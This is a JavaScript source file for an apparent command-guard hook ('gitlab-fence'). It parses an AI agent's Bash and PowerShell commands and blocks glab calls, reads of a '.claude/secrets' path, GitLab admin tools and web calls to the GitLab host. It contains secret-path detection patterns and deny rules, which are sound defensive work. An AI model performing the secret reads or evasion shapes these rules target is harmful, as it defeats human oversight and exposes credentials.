      if (SUDO_VALUE_FLAGS.has('-' + t[k])) return k === t.length - 1 ? 2 : 1;
    }
  }
  return 1;
}

/**
 * Drops leading reserved words and a one-line `case` arm head (`case x in
 * a)`, or a bare `b)` arm after `;;`) so the first token is the command word.
 */
function stripReservedPrefix(tokensIn) {
  let tokens = tokensIn;
  let i = 0;
  for (;;) {
    // A leading subshell `(` (any nesting, glued or spaced) opens a group whose
    // first command word is what follows it, so a function header or reserved
    // word right after it must still be seen. A complete arm head like `(a)` is
    // not an opener and is handled by the arm-head rule below.
    if (i < tokens.length && tokens[i].startsWith('(') && !/^\(?[^()\s]*\)$/.test(tokens[i])) {
      const rest = tokens[i].replace(/^\(+/, '');
      tokens = tokens.slice();
      tokens[i] = rest;
      if (rest === '') i++;
      continue;
    }
    if (i < tokens.length && FENCE_RESERVED_WORDS.has(tokens[i])) { i++; continue; }
    // #908: `time [-p] [--]` and an array-element assignment prefix (`a[1]=2 CMD`)
    // are consumed by the shell before the command word.
    if (i < tokens.length && BASH_ARRAY_ASSIGN_RE.test(tokens[i])) { i++; continue; }
    if (i < tokens.length && tokens[i] === 'time') {
      i++;
      while (i < tokens.length && (tokens[i] === '-p' || tokens[i] === '--')) i++;
      continue;
    }
    // Function definition header (structural, see stripFunctionHeader()): the
    // body runs whenever the function is called, so it is checked as commands.
    if (i < tokens.length) {
      const afterHeader = stripFunctionHeader(tokens.slice(i));
      if (afterHeader !== null) { tokens = afterHeader; i = 0; continue; }
    }
    // `case WORD in PATTERN) CMD`: the arm head ends at the first token
    // closing with `)`; a bare arm segment (`PATTERN) CMD`) is the same shape.
    if (i < tokens.length && tokens[i] === 'case') {
      const inIdx = tokens.indexOf('in', i);
      if (inIdx === -1) break;
      const close = tokens.findIndex((t, k) => k > inIdx && t.endsWith(')'));
      if (close === -1) break;
      i = close + 1;
      continue;
    }
    if (i < tokens.length && /^\(?[^()\s]*\)$/.test(tokens[i]) && tokens[i] !== ')') { i++; continue; }
    break;
  }
  return tokens.slice(i);
}

/**
 * `resolveCommand()` plus the #910 pre-steps: reserved-word prefixes before
 * it, and `sudo` (with its options and `NAME=value` assignments) after it,
 * looped so `sudo env glab`, `! sudo glab` and the like all resolve.
 */
function resolveFenceCommand(segment) {
  let tokens = segment;
  for (let guard = 0; guard < 32; guard++) {
    const resolved = resolveCommand(stripReservedPrefix(tokens));
    if (resolved.command === null || shellTokenize.commandBasename(resolved.command) !== 'sudo') return resolved;
    let i = 0;
    const a = resolved.args;
    while (i < a.length) {
      if (a[i] === '--') { i++; break; }
      if (a[i].startsWith('-') && a[i] !== '-') { i += sudoOptionWidth(a, i); continue; }
      if (shellTokenize.ENV_ASSIGN_RE.test(a[i])) { i++; continue; }
      break;
    }
    if (i >= a.length) return { command: null, args: [] };
    tokens = a.slice(i);
  }
  return { command: null, args: [] };
}

/**
 * Evaluates one command-line STRING (the top-level `tool_input.command`, or
 * the inner string of a `sh -c "..."`/`bash -c "..."` recursion) against
 * every check this hook makes, by tokenizing it into segments and checking
 * each one with `checkSegment()` above. Returns `null` on allow, or a
 * deny-message string. `depth` bounds the `-c` recursion (see
 * `MAX_RECURSION_DEPTH`). Tokenizes `commandText` exactly ONCE, then groups
 * it into segments TWICE — once for the escape-processed `value` (the
 * normal, pre-#278 pipeline) and once for the raw source `raw` (#278's own
 * leg, see the header comment) — both calls share the same token array, so
 * the two segment arrays are shape-for-shape aligned and can be zipped by
 * index (`shellTokenize.groupSegments()`'s own header explains why).
 * Because this same function is what a `sh -c`/`bash -c` recursion re-enters
 * on its inner string (`checkSegment()` above), the raw-text leg applies at
 * every recursion level this way, not only at the top of the command line.
 */
function evaluateCommandString(commandText, depth, getHostResult, globExempt, varsIn) {
  // Literal variable assignments seen so far on this command line (#1152), shared with nested strings.
  const vars = varsIn || new Map();
  // MCP-FENCE-33: comments are skipped by the tokenizer, so an apostrophe in one cannot flip the quoting
  // and its words are never command words. A comment is still scanned for a secrets path, as before.
  const tokens = shellTokenize.tokenize(commandText, { comments: true });
  if ((tokens.comments || []).some((c) => SECRETS_PATH_RE.test(c))) return PAT_DENY_MESSAGE;
  const segments = shellTokenize.groupSegments(tokens);
  const rawSegments = shellTokenize.groupSegments(tokens, 'raw');

  // The operators following each segment, to spot the `;;` / `;&` that ends a
  // `case` arm (groupSegments() drops them).
  const afterOps = [];
  {
    let idx = -1;
    let started = false;
    for (const t of tokens) {
      if (t.type === 'op') {
        started = false;
        if (idx >= 0) afterOps[idx] += t.value;
      } else if (!started) {
        started = true;
        idx++;
        afterOps[idx] = '';
      }
    }
  }
  // MCP-FENCE-31 (case patterns): the words of a `case` pattern list (`a*)`,
  // `b?|c)`, `[0-9]*)`) are glob patterns, not command words, so they are exempt
  // from the glob rule; the arm's body after the `)` is checked as an ordinary segment.
  let caseDepth = 0;
  let patternPos = false;
  let arithOpen = false;
  for (let i = 0; i < segments.length; i++) {
    let seg = segments[i];
    let raw = rawSegments[i];
    let head = null;
    // `(( ))` as a command and the `for ((a;b;c))` header are arithmetic text (it may span
    // several segments, split at the `;`): exempt from the glob rule up to the closing `))`.
    let arithSeg = false;
    if (arithOpen) {
      arithSeg = true;
      if (seg.join(' ').includes('))')) arithOpen = false;
    } else {
      const lead = seg[0] === 'for' ? seg[1] : seg[0];
      if (lead && lead.startsWith('((')) {
        // The statement text from the lead on, across the `;`-split segments, to test the first paren.
        let text = seg.slice(seg[0] === 'for' ? 1 : 0).join(' ') + (afterOps[i] || '');
        for (let j = i + 1; j < segments.length && text.length < 4096; j++) {
          text += ' ' + segments[j].join(' ') + (afterOps[j] || '');
        }
        if (isDoubleParenArithmetic(text)) {
          arithSeg = true;
          if (!seg.join(' ').includes('))')) arithOpen = true;
        }
      }
    }
    if (patternPos) {
      if (seg[0] === 'esac') {
        patternPos = false;
        caseDepth = Math.max(0, caseDepth - 1);
      } else if (seg[0].endsWith(')')) {
        patternPos = false;
        seg = seg.slice(1);
        raw = raw.slice(1);
      } else if (seg.length === 1) {
        // A pattern alternative before a `|` (`b?|c)`): still in the pattern list.
        continue;
      } else {
        patternPos = false;
      }
    } else if (seg[0] === 'case' && seg[2] === 'in') {
      caseDepth++;
      const rest = seg.slice(3);
      head = seg.slice(0, 3);
      if (rest.length === 0 || (rest.length === 1 && !rest[0].endsWith(')'))) {
        patternPos = true;
        seg = [];
      } else if (rest[0].endsWith(')')) {
        seg = rest.slice(1);
        raw = raw.slice(4);
      }
    }
    if (head !== null) {
      const hv = checkSegment(head, depth, getHostResult, raw ? rawSegments[i].slice(0, 3) : undefined, globExempt, vars);
      if (hv !== null) return hv;
    }
    if (seg.length > 0) {
      const verdict = checkSegment(seg, depth, getHostResult, raw, globExempt || arithSeg, vars);
      if (verdict !== null) return verdict;
    }
    if (caseDepth > 0 && (afterOps[i].includes(';;') || afterOps[i].includes(';&'))) patternPos = true;
  }

  // #316 — recursively re-evaluate every $(...)/backtick substitution body
  // THIS level's own tokenize() pass surfaced, through this SAME function
  // (never a second, parallel path) — the identical treatment a `-c`/`eval`
  // string already gets above, reusing shell-tokenize.cjs's new
  // collectSubstitutions() rather than growing a bespoke scan here. Bounded
  // by the SAME MAX_RECURSION_DEPTH: fail CLOSED, not open, once the
  // bound is reached with a substitution body still left uninspected (see
  // command-resolve.cjs's own header for the full decision); when there is
  // no substitution/here-doc at this level at all, hitting the bound denies
  // nothing, there is simply nothing left uninspected.
  const substitutions = shellTokenize.collectSubstitutions(tokens);
  // #388 — recursively re-evaluate every here-doc body THIS level's own
  // tokenize() pass surfaced, through this SAME function, exactly the
  // treatment git-bans-guard.cjs's own evaluateCommandString() already gives
  // it (see the header comment, "Here-doc body recursion") — never a private
  // copy of that recursion. Combined with the substitution check above under
  // ONE bound check, mirroring that sibling exactly: a segment carrying
  // EITHER shape of unrecursed content at the bound fails CLOSED once, not
  // via two independently-triggered checks.
  const heredocs = shellTokenize.collectHeredocs(tokens);
  if (substitutions.length > 0 || heredocs.length > 0) {
    if (depth >= MAX_RECURSION_DEPTH) return commandResolve.RECURSION_BOUND_DENY_MESSAGE;
    for (const body of substitutions) {
      // A `$(` body that is ONE parenthesised group, opened with no space after `$(`, is the inside of
      // `$(( ))` arithmetic; `$( (cmd) )`, `$((a) | b)` and a backtick body are subshells, checked as
      // commands. Its own words
      // (`*` is a multiplication) are exempt, but a substitution nested in it runs as a
      // command and is checked with the exemption reset (it is per level, never inherited).
      const verdict = evaluateCommandString(body, depth + 1, getHostResult, isArithmeticBody(body) && !shellTokenize.isBacktickBody(tokens, body), vars);
      if (verdict !== null) return verdict;
    }
    // MCP-FENCE-31 (fail closed): every heredoc body reaching this level is checked as shell code. The
    // bodies of the exempt shapes are not among them: main() takes them out before this runs and checks
    // them on their own with the glob rule off (MCP-FENCE-34).
    for (const heredoc of heredocs) {
      const verdict = evaluateCommandString(heredoc.body, depth + 1, getHostResult, false, vars);
      if (verdict !== null) return verdict;
    }
  }

  return null;
}

// Raw-text backstop messages (see the header comment, "raw-text backstop"). Each
// is a module constant so legOf() identifies the leg by identity.
const PS_BACKSTOP_NOTE =
  'The gitlab-fence compares the raw text of a PowerShell call with its guarded markers before parsing it, so a ' +
  'command that only mentions one is refused too (an accepted false positive): rephrase without the word or path. ';
const PS_BACKSTOP_GLAB = '**Blocked: this PowerShell command contains the word `glab`.** ' + PS_BACKSTOP_NOTE + GLAB_DENY_MESSAGE;
const PS_BACKSTOP_PAT = '**Blocked: this PowerShell command contains a path under the secrets directory.** ' + PS_BACKSTOP_NOTE + PAT_DENY_MESSAGE;
const PS_BACKSTOP_ADMIN =
  '**Blocked: this PowerShell command contains `gitlab-rails`, `gitlab-rake` or `gitlab-psql`, the GitLab server\'s ' +
  'admin command line.** ' + PS_BACKSTOP_NOTE + 'The read-only `gitlab-rake gitlab:check` and `gitlab:env:info` run through the Bash tool.' + ADMIN_NOTE_TAIL;
function psBackstopHostMessage(hostHit) {
  return '**Blocked: this PowerShell command contains the GitLab host (`' + hostHit + '`).** ' + PS_BACKSTOP_NOTE + curlDenyMessage(hostHit);
}

/**
 * The raw-text backstop. Returns null or a deny message. Runs on the command
 * text as received, lower-cased with backticks removed (a backtick splits a
 * word without changing what PowerShell runs), before and independently of the
 * tokenizer.
 */
function powershellBackstop(commandText, getHostResult) {
  const text = commandText.toLowerCase().replace(/`/g, '');
  if (/\bglab\b/.test(text)) return PS_BACKSTOP_GLAB;
  if (/\.claude[\\/]+secrets/.test(text)) return PS_BACKSTOP_PAT;
  if (/\bgitlab-(?:rails|rake|psql)\b/.test(text)) return PS_BACKSTOP_ADMIN;
  // With no determinable host there is nothing to match here; MCP-FENCE-5
  // still denies every web call in the parsed pass.
  const hostResult = getHostResult();
  if (hostResult.known) {
    for (const pattern of hostResult.patterns) {
      if (text.includes(pattern.toLowerCase())) return psBackstopHostMessage(pattern);
    }
  }
  return null;
}

function powershellUnanalysableMessage(reason) {
  return (
    '**Blocked: this PowerShell command could not be analysed (' + reason + ').** The gitlab-fence ' +
    'checks every PowerShell command for `glab`, a web call to the project\'s GitLab host and a reference ' +
    'to the secrets directory, and it cannot rule those out in a command it cannot read, so the call is ' +
    'refused. Rephrase it as a plain command with literal arguments: write the command name out (no ' +
    '`& $variable`, no `Invoke-Expression` of a variable or of pipeline input) and close every quote and ' +
    'bracket. For GitLab itself use the `mcp__mcp-gitlab-<role>__*` tools.'
  );
}

/**
 * One command from the PowerShell tokenizer against the three rules (the
 * PowerShell counterpart of checkSegment() above). Returns null, a deny
 * message, or { unanalysable: reason } for a computed web argument. Secrets and host matching look at the dequoted tokens AND the raw
 * source words, since a backtick or a quote can split a word.
 */
function checkPowerShellCommand(cmd, getHostResult) {
  if (cmd.base === 'git') return null;
  if (cmd.base === 'glab') return GLAB_DENY_MESSAGE;
  const words = [cmd.name, ...cmd.args, ...cmd.raw];
  if (words.some((w) => SECRETS_PATH_RE.test(w))) return PAT_DENY_MESSAGE;
  // MCP-FENCE-26: the raw-text backstop already denied the rails/rake/psql words;
  // this parsed leg adds `gitlab-backup restore`, direct or through a container exec.
  const adminVerdict = checkAdminSegment(cmd.base, cmd.args, 1, getHostResult);
  if (adminVerdict !== null) return adminVerdict;
  if (cmd.web) {
    // A URL built at run time (variable, subexpression, concatenation, splat)
    // hides the host: treated as possibly the GitLab host, like an
    // indeterminate configuration, whatever host the computation would give.
    if (cmd.computed) return { unanalysable: 'a web command with a computed argument' };
    const hostResult = getHostResult();
    if (!hostResult.known) return CURL_HOST_UNKNOWN_MESSAGE;
    const hostHit = words.find((w) => argMatchesHost(w, hostResult.patterns));
    if (hostHit !== undefined) return curlDenyMessage(hostHit);
  }
  return null;
}

/**
 * Evaluates a PowerShell command line. Returns null on allow, a deny-message
 * string, or { unanalysable: reason } when the tokenizer cannot read it (the
 * caller denies - see the header comment, "PowerShell calls").
 */
function evaluatePowerShell(commandText, getHostResult, powershellTokenize) {
  const analysis = powershellTokenize.analyse(commandText);
  if (!analysis.ok) return { unanalysable: analysis.reason };
  for (const cmd of analysis.commands) {
    const verdict = checkPowerShellCommand(cmd, getHostResult);
    if (verdict !== null) return verdict;
  }
  // A `bash -c` string inside the PowerShell text: this file's Bash pipeline.
  for (const nested of analysis.nested) {
    const verdict = evaluateCommandString(nested.command, 1, getHostResult);
    if (verdict !== null) return verdict;
  }
  return null;
}

// Which leg of this hook produced `verdict` — the messages are module
// constants (or, for the curl host leg, the one remaining builder), so the
// leg is identified by identity, never by matching message text.
function legOf(verdict) {
  if (verdict === GLAB_DENY_MESSAGE || verdict === PS_BACKSTOP_GLAB) return 'glab-direct';
  if (verdict === PS_BACKSTOP_ADMIN || verdict === ADMIN_RAILS_DENY_MESSAGE || verdict === ADMIN_RAKE_DENY_MESSAGE ||
      verdict === ADMIN_PSQL_DENY_MESSAGE || verdict === ADMIN_RESTORE_DENY_MESSAGE) return 'gitlab-admin';
  if (verdict === PAT_DENY_MESSAGE || verdict === PS_BACKSTOP_PAT) return 'pat-read';
  if (verdict === BASH_GLOB_DENY_MESSAGE) return 'bash-unanalysable';
  if (verdict === CURL_HOST_UNKNOWN_MESSAGE) return 'curl-host-unknown';
  if (verdict === MODULE_LOAD_FAILURE_MESSAGE) return 'module-load-failure';
  if (commandResolve && verdict === commandResolve.RECURSION_BOUND_DENY_MESSAGE) return 'recursion-bound';
  return 'curl-host';
}

function main() {
  let input;
  try {
    input = JSON.parse(readStdin());
  } catch {
    return allow();
  }

  const command = input && input.tool_input && input.tool_input.command;
  if (typeof command !== 'string' || command.trim() === '') return allow();

  // The shared tokenizer / wrapper-resolution modules failed to load at
  // require time — fail CLOSED, not open, as of #276 rework r2 (see the
  // header comment, "Module load failure — fail CLOSED"): every check this
  // hook makes depends on them, so there is nothing left to verify with.
  if (!shellTokenize || !commandResolve) return deny(MODULE_LOAD_FAILURE_MESSAGE, 'module-load-failure', input);

  // Host discovery shells out to `git`; compute it at most once per
  // invocation, and only if a curl/wget segment actually needs it.
  let hostResultCache;
  const getHostResult = () => {
    if (hostResultCache === undefined) hostResultCache = discoverGitlabHostResult();
    return hostResultCache;
  };

  if (typeof input.tool_name === 'string' && input.tool_name.toLowerCase() === 'powershell') {
    // The PowerShell path has its OWN catch, and it denies: the outer catch
    // below is the Bash path's fail-open and must never be reached from here
    // (a stack overflow on deeply nested quotes, or any unforeseen defect,
    // would otherwise allow the call).
    let psVerdict;
    try {
      // Raw-text backstop first: it needs neither the tokenizer nor a
      // successful parse.
      psVerdict = powershellBackstop(command, getHostResult);
      if (psVerdict === null) {
        const powershellTokenize = loadPowershellTokenize();
        if (!powershellTokenize) return deny(MODULE_LOAD_FAILURE_MESSAGE, 'module-load-failure', input);
        psVerdict = evaluatePowerShell(command, getHostResult, powershellTokenize);
      }
    } catch {
      psVerdict = { unanalysable: 'internal error' };
    }
    if (psVerdict === null) return allow();
    if (typeof psVerdict === 'object') {
      return deny(powershellUnanalysableMessage(psVerdict.unanalysable), 'powershell-unanalysable', input);
    }
    return deny(psVerdict, legOf(psVerdict), input);
  }

  // MCP-FENCE-34: the bodies the shared shape allow-list returns are exempt from the glob rule only.
  // They are cut out of the text, so no raw-text or glob check reads them there, and each is then
  // checked on its own, as shell code, with the glob rule off; every other rule still applies to it.
  const vars = new Map();
  const exempt = shellTokenize.exemptHeredocBodies(command);
  let verdict = evaluateCommandString(shellTokenize.stripExemptHeredocBodies(command), 0, getHostResult, false, vars);
  for (let e = 0; verdict === null && e < exempt.length; e++) {
    verdict = evaluateCommandString(command.slice(exempt[e].start, exempt[e].end), 1, getHostResult, true, vars);
  }
  if (verdict !== null) return deny(verdict, legOf(verdict), input);
  return allow();
}

try {
  main();
} catch {
  // Fail-open on any unexpected error — same discipline as the other hooks
  // in this file's family: a broken guard must never block every Bash call.
  allow();
}
